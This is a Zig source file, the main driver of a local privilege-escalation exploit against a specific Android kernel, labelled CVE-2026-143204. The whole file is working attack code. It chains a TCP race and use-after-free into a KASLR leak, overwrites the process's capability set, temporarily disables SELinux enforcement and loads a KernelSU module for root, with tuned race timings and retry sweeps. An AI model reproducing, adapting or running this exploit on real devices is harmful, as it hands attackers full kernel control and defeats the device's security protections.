//! o3pe — CVE-2026-143204 privilege escalation path (project o3-143204-pe).
//!
//! Single executable, single process chain (no external phase binaries):
//!   1. arm tracefs kprobes, fork -> child credential pointer (pcr probe)
//!   2. leak stage(s): IPv6 TCP role-switch race -> dangling skb ->
//!      pipe_buffer reclaim -> anon_pipe_buf_ops -> KASLR slide
//!   3. mb phase (only if cmdline carries module_blacklist=)
//!   4. cap phase: final stage(s) with sock_rfree on cred->cap_effective
//!   5. enforce phase: final stage(s) with __sock_wfree on selinux_state,
//!      run right before LKM load and restored to enforcing=1 immediately after
//!   6. load an arbitrary compatible LKM from /data/local/tmp/ksu.ko
//!
//! Failure semantics: once any attempt has morphed a listener (or the leak
//! gate passed), the process owns descriptors that reference freed kernel
//! objects.  It must NEVER exit or close them; it quarantines (pause
//! forever) instead.  Retries are only allowed before such state exists.

const std = @import("std");
const s = @import("xr_sys.zig");
const sys = @import("sys.zig");
const log = @import("log.zig");
const net = @import("xr_net.zig");
const race = @import("xr_race.zig");
const leak = @import("xr_leak.zig");
const root = @import("xr_root.zig");
const ksu = @import("ksu.zig");

// Tuned for the target kernel on device (raw-syscall cntvct clock):
// base morph delay 20 us, 95 BPF_DIV instructions, zigzag sweep step 2 us.
const LEAK_DELAY: u32 = 20;
const EXP_DELAY: u32 = 20;
const X_DIVS: u32 = 95;
const SWEEP_STEP: u32 = 2;

const KSU_KO: [*:0]const u8 = "/data/local/tmp/ksu.ko";

const Stop = enum { full, leak, enforce, cap };

/// Optional single argument: stop after a phase for bring-up / debugging.
/// No argument runs the full chain.
fn parseStop() Stop {
    var buf: [512]u8 = undefined;
    const text = sys.readFile("/proc/self/cmdline", &buf) catch return .full;
    const first_z = std.mem.indexOfScalar(u8, text, 0) orelse return .full;
    const start = first_z + 1;
    if (start >= text.len) return .full;
    const end = std.mem.indexOfScalarPos(u8, text, start, 0) orelse text.len;
    const arg = text[start..end];
    if (arg.len == 0) return .full;
    if (std.mem.eql(u8, arg, "leak")) return .leak;
    if (std.mem.eql(u8, arg, "enforce")) return .enforce;
    if (std.mem.eql(u8, arg, "cap")) return .cap;
    if (std.mem.eql(u8, arg, "help") or std.mem.eql(u8, arg, "-h") or std.mem.eql(u8, arg, "--help")) {
        log.print("usage: o3pe [leak|enforce|cap]\n", .{});
        log.event("kind=result status=fail reason=usage", .{});
        log.event("kind=exit code=0", .{});
        sys.exit(0);
    }
    log.eprint("usage: o3pe [leak|enforce|cap]\n", .{});
    log.event("kind=result status=fail reason=bad_arguments", .{});
    log.event("kind=exit code=2", .{});
    sys.exit(2);
}

/// Quarantine: keep the process (and all its hazardous fds) alive forever.
/// Must never be replaced by exit while dangling kernel objects exist.
fn quarantine(success: bool, msg: []const u8) noreturn {
    log.event("kind=result status={s} reason={s}", .{ if (success) "ok" else "fail", msg });
    log.print("QUARANTINE success={d} reason={s}\n", .{ @intFromBool(success), msg });
    _ = sys.writeFile("/proc/self/oom_score_adj", "-1000") catch {};
    // Remove probes / disable tracing for good, then sleep with no timer:
    // a 1 s nanosleep loop keeps waking a CPU forever and shows up as idle
    // battery drain after root.
    root.cleanupTrace();
    var park: u32 = 0;
    while (true) s.futexWaitInfinite(&park, 0);
}

/// Pre-hazard exit: remove tracefs probes / stop tracing first so a failed
/// run never leaves kprobes armed or the irq trace group flooding.
fn exitClean(code: u32) noreturn {
    log.event("kind=result status={s} reason=exit_{d}", .{ if (code == 0) "ok" else "fail", code });
    log.event("kind=exit code={d}", .{code});
    root.cleanupTrace();
    sys.exit(code);
}

/// Put SELinux back into enforcing mode after the temporary permissive window
/// used for finit_module.  KernelSU's late-load init already writes
/// /sys/fs/selinux/enforce=1 on success; this best-effort selinuxfs write
/// covers EEXIST/failed loads and verifies the final state so the device is
/// never left globally permissive (a conspicuous and insecure side effect).
fn restoreEnforce(changed: bool) void {
    if (!changed) return;
    // Always attempt the restore write: a failed read must not be mistaken
    // for "already enforcing" and leave SELinux globally permissive.
    sys.writeFile("/sys/fs/selinux/enforce", "1") catch |err| {
        log.eprint("[!] selinux enforce restore write failed err={s}\n", .{@errorName(err)});
    };
    if (root.readEnforce() catch false) {
        log.print("[+] SELINUX_RESTORED enforce=1\n", .{});
    } else {
        log.print("[!] SELINUX_RESTORE_FAILED enforce!=1\n", .{});
    }
}

const Phase = struct {
    mode: root.Mode,
    bias: u32,
    mb_target: u64,
};

/// Per-stage morph delay when a sweep step is requested: zigzag around the
/// tuned base (base, +s, -s, +2s, -2s, ...) so a boot whose CPU frequency /
/// filter duration shifts the optimum in either direction still lands in the
/// window within the stage budget.
fn stageDelay(base: u32, step: u32, stage: u32) u32 {
    if (step == 0 or stage == 0) return base;
    const mag = ((stage + 1) / 2) * step;
    if ((stage & 1) == 1) return base + mag;
    return if (base > mag) base - mag else 1;
}

/// Leak-stage delay order: try shorter morph delays first because a gate
/// miss with `inflight=false` means the old peer finished before Q sampled
/// (the morph/Q start must move earlier), then cover the longer half.  For 8
/// stages this covers the same set as `stageDelay` (base ± k*step).
fn leakStageDelay(base: u32, step: u32, stage: u32) u32 {
    if (step == 0 or stage == 0) return base;
    if (stage <= 3) {
        const mag = stage * step;
        return if (base > mag) base - mag else 1;
    }
    return base + (stage - 3) * step;
}

fn runPhase(ph: Phase, cpus: [4]u32, filter: []const net.SockFilter, slide: u64, cred: u64) bool {
    const b = ph.bias;
    // Warm-up: arm + drain the guard sockets once, never shoots.
    // Reference CPU rotation for warmup is cpu_ring[1],[2],[3],[0].
    switch (root.runStage(ph.mode, 0, b, EXP_DELAY, filter, cpus[1], cpus[2], cpus[3], cpus[0], slide, cred, ph.mb_target, true)) {
        .fatal => quarantine(false, "warmup stage fatal"),
        else => {},
    }
    root.clearTrace();

    // Sweep the full (rotation x delay) grid around the tuned window: each
    // delay is tried with all four CPU role rotations before moving on, so a
    // single gate-ok timing does not depend on the paired zigzag ordering.
    // 4 rotations * 8 delays = 32 stages; gate misses are cheap and retryable.
    const FINAL_DELAYS = [_]u32{ 20, 22, 18, 24, 16, 26, 14, 28 };
    var fstage: u32 = 0;
    while (fstage < FINAL_DELAYS.len * 4) : (fstage += 1) {
        if (fstage != 0 and s.expired()) {
            log.eprint("[-] phase={s} deadline reached at stage {d}\n", .{ @tagName(ph.mode), fstage });
            break;
        }
        const r = fstage % 4;
        const sdelay = FINAL_DELAYS[(fstage / 4) % FINAL_DELAYS.len];
        log.print("[*] phase={s} final stage {d} delay={d} cpu_rot={d}\n", .{ @tagName(ph.mode), fstage, sdelay, r });
        switch (root.runStage(ph.mode, fstage, b, sdelay, filter, cpus[r], cpus[(r + 1) & 3], cpus[(r + 2) & 3], cpus[(r + 3) & 3], slide, cred, ph.mb_target, false)) {
            .ok => {
                root.stopTrace();
                return true;
            },
            .miss => continue,
            .fatal => quarantine(false, "final stage fatal"),
        }
    }
    return false;
}

pub fn main() void {
    log.event("kind=start profile=143204", .{});
    s.ignoreFatalSignals();
    s.deadline_ms = s.nowMs() + 280_000;
    s.initFastClock();
    // Persist the shell-created log directory entry before any hazard exists.
    sys.fsyncPath("/data/local/tmp");
    const stop = parseStop();

    // Raise RLIMIT_NOFILE to the hard limit (guard sockets + uhid spray).
    if (s.getRlimit(s.RLIMIT_NOFILE)) |lim| {
        var raised = lim;
        raised.cur = lim.max;
        s.setRlimit(s.RLIMIT_NOFILE, raised) catch {};
    } else |_| {}

    var cpus: [4]u32 = undefined;
    var n_cpu: u32 = 0;
    const mask = s.getAffinity() catch {
        log.eprint("[-] sched_getaffinity failed\n", .{});
        exitClean(1);
    };
    var b: u32 = 0;
    while (b < 64 and n_cpu < 4) : (b += 1) {
        if ((mask & (@as(u64, 1) << @intCast(b))) != 0) {
            cpus[n_cpu] = b;
            n_cpu += 1;
        }
    }
    if (n_cpu < 4) {
        log.eprint("[-] need 4 CPUs, have {d}\n", .{n_cpu});
        exitClean(1);
    }

    // Only the gc3c layout is covered by this port.
    const uts = sys.uname();
    const rel = sys.releaseStr(&uts);
    if (std.mem.indexOf(u8, rel, "gc3cd730ba182") == null) {
        log.eprint("KPROF_UNSUPPORTED release={s}\n", .{rel});
        exitClean(1);
    }
    log.print("[i] kernel {s}\n", .{rel});

    root.setupTrace() catch |err| {
        log.eprint("[-] trace setup failed err={s}\n", .{@errorName(err)});
        exitClean(1);
    };
    const cred = root.ownCredSetup() catch |err| {
        log.eprint("[-] own cred setup failed err={s}\n", .{@errorName(err)});
        exitClean(1);
    };
    log.print("[i] cred={x} cpus={d},{d},{d},{d}\n", .{ cred, cpus[0], cpus[1], cpus[2], cpus[3] });

    // The leak stages do not read trace at all (only final stages do, and
    // each re-arms it after clearTrace): stop the irq event flood for the
    // whole leak phase.
    root.stopTrace();
    const filter = net.buildHotFilter(X_DIVS) catch {
        log.eprint("[-] filter build failed\n", .{});
        exitClean(1);
    };

    log.event("kind=phase name=leak", .{});
    var slide: u64 = 0;
    var got = false;
    var stage: u32 = 0;
    while (stage < 8 and !got) : (stage += 1) {
        const r = stage % 4;
        const ldelay = leakStageDelay(LEAK_DELAY, SWEEP_STEP, stage);
        log.print("[*] leak stage {d} delay={d}\n", .{ stage, ldelay });
        switch (leak.runLeakStage(stage, ldelay, filter, cpus[r], cpus[(r + 1) % 4], cpus[(r + 2) % 4], cpus[(r + 3) % 4], &slide)) {
            .ok => got = true,
            .miss => {},
            .fatal => quarantine(false, "leak stage fatal"),
        }
    }
    if (!got) {
        log.eprint("[-] P2_LEAK_FAIL\n", .{});
        if (race.hazard_retained) quarantine(false, "leak exhausted");
        exitClean(1);
    }
    log.print("[+] P2_SLIDE slide={x}\n", .{slide});
    log.event("kind=phase name=leak_ok slide={x}", .{slide});
    if (stop == .leak) quarantine(true, "stop_after_leak");

    // ---- phase 1: clear module_blacklist if present ----------------------
    const mb_ptr = root.readModuleBlacklistPtr() catch |err| {
        log.eprint("[-] mb pointer probe failed err={s}\n", .{@errorName(err)});
        quarantine(false, "mb probe failed");
    };
    if (mb_ptr) |ptr| {
        log.print("[*] phase module_blacklist ptr={x}\n", .{ptr});
        if (!runPhase(.{ .mode = .mb, .bias = 512, .mb_target = ptr }, cpus, filter, slide, cred)) {
            quarantine(false, "mb stages exhausted");
        }
        log.print("[+] MB_CLEARED\n", .{});
    } else {
        log.print("[i] module_blacklist not set\n", .{});
    }

    // ---- phase 2: cap_effective --------------------------------------------
    log.event("kind=phase name=cap", .{});
    log.print("[*] phase cap\n", .{});
    if (!runPhase(.{ .mode = .cap, .bias = 1024, .mb_target = 0 }, cpus, filter, slide, cred)) {
        quarantine(false, "cap stages exhausted");
    }
    log.print("[+] CAPEFF_FULL uid={d}\n", .{s.getuid()});
    if (stop == .cap) quarantine(true, "stop_after_cap");

    // ---- phase 3: SELinux permissive, only for the LKM load ---------------
    // Delay the global selinux_state.enforcing write until immediately before
    // finit_module (it is only needed for the kernel_load_module SELinux
    // check), and skip it completely when KernelSU is already live.  The
    // window where /sys/fs/selinux/enforce reads 0 is therefore a few
    // instructions/milliseconds instead of multiple race phases.
    var enforce_changed = false;
    if (!ksu.moduleLive()) {
        if (root.readEnforce() catch true) {
            log.print("[*] phase enforce\n", .{});
            if (!runPhase(.{ .mode = .enforce, .bias = 0, .mb_target = 0 }, cpus, filter, slide, cred)) {
                quarantine(false, "enforce stages exhausted");
            }
            log.print("[+] ENFORCE_HIT\n", .{});
            enforce_changed = !(root.readEnforce() catch true);
        } else {
            log.print("[i] enforce already 0\n", .{});
        }
    } else {
        log.print("[i] kernelsu already live; skipping SELinux permissive\n", .{});
    }
    if (stop == .enforce) {
        restoreEnforce(enforce_changed);
        quarantine(true, "stop_after_enforce");
    }

    // Install /data/local/tmp/ksu.ko: any official or derivative LKM built
    // for a compatible kernel works, because symbols are resolved by name
    // against the embedded curated target-kernel symbol table (see ksu.zig;
    // regenerate with tools/gen_kallsyms.py --ko <module.ko> for another LKM).
    log.event("kind=phase name=module", .{});
    var ksu_ok = false;
    var ksu_live = ksu.moduleLive();
    if (ksu.loadFile(KSU_KO, slide, "allow_shell=1")) |st| {
        log.print("[+] KSU_INPROC_FINIT ok bound={d} missing={d} size={d}\n", .{ st.bound, st.missing, st.size });
        ksu_ok = true;
        ksu_live = true;
    } else |err| {
        log.print("[*] KSU_INPROC_FINIT err={s} kernelsu_live={}\n", .{ @errorName(err), ksu_live });
        if (err == error.AlreadyExists) {
            ksu_ok = true;
            ksu_live = true;
        }
    }
    // Do NOT auto-load auxiliary helper modules: they are not needed for `su`,
    // and such helpers register hot-path kprobes (e.g. invoke_syscall), which
    // shows up as system-wide CPU / battery drain.  Remove any stale helper
    // file from the device too if it is still there.

    // Restore enforcing=1 even if the LKM load failed or hit EEXIST:
    // KernelSU normally does this in its late-load init, but relying on that
    // alone leaves the device globally permissive on load failure.
    restoreEnforce(enforce_changed);

    // Hold every descriptor forever either way: the cap_eff stage has
    // already left hazardous kernel state behind.
    ksu_live = ksu.moduleLive();
    const capeff = root.capEff() orelse 0;
    log.print("[+] ROOT_PROOF uid={d} capeff={x} kernelsu_live={}\n", .{ s.getuid(), capeff, ksu_live });
    quarantine(ksu_ok or ksu_live, "root");
}
